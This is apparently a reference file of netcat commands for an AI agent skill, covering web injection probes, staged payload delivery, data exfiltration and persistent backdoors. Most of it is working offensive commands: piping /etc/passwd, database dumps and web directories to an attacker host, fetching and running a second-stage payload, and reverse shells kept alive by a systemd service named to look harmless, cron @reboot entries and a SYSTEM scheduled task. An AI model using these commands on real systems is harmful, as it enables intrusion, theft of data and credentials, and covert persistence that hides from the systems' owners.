# Common Patterns

Detailed common patterns for the `network-netcat` skill, moved out of SKILL.md to keep it concise. Load when the SKILL.md summary is not enough.

### Pattern 1: Web Server Vulnerability Validation

```bash
# Test for command injection vulnerability
echo -e "GET /?cmd=id HTTP/1.0\r\n\r\n" | nc <target-ip> 80

# SQL injection parameter testing
echo -e "GET /page?id=1' OR '1'='1 HTTP/1.0\r\n\r\n" | nc <target-ip> 80

# Test HTTP methods
echo -e "OPTIONS / HTTP/1.0\r\n\r\n" | nc <target-ip> 80
```

### Pattern 2: Multi-stage Payload Delivery

```bash
# Stage 1: Attacker listener
nc -lvnp 4444 > stage2_payload.sh

# Stage 2: Target downloads next stage
nc <attacker-ip> 4444 < /dev/null > /tmp/stage2.sh
chmod +x /tmp/stage2.sh
/tmp/stage2.sh

# Stage 3: Execute downloaded payload
# (payload establishes full reverse shell)
```

### Pattern 3: Data Exfiltration

```bash
# Exfiltrate sensitive files
cat /etc/passwd | nc <attacker-ip> 5555

# Exfiltrate database dump
mysqldump -u root -p database_name | nc <attacker-ip> 5555

# Compress and exfiltrate directory
tar czf - /var/www/html | nc <attacker-ip> 5555

# Receiver
nc -lvnp 5555 > exfiltrated_data.tar.gz
```

### Pattern 4: Persistent Backdoor (Authorized Testing)

```bash
# Create systemd service for persistence (Linux)
cat > /etc/systemd/system/netcat-backdoor.service <<EOF
[Unit]
Description=Network Connectivity Check
After=network.target

[Service]
Type=simple
ExecStart=/bin/nc <attacker-ip> 4444 -e /bin/bash
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
EOF

systemctl enable netcat-backdoor.service
systemctl start netcat-backdoor.service

# Cron-based persistence
(crontab -l; echo "@reboot /bin/nc <attacker-ip> 4444 -e /bin/bash") | crontab -

# Windows scheduled task
schtasks /create /tn "NetworkCheck" /tr "C:\ncat.exe <attacker-ip> 4444 -e cmd.exe" /sc onstart /ru System
```
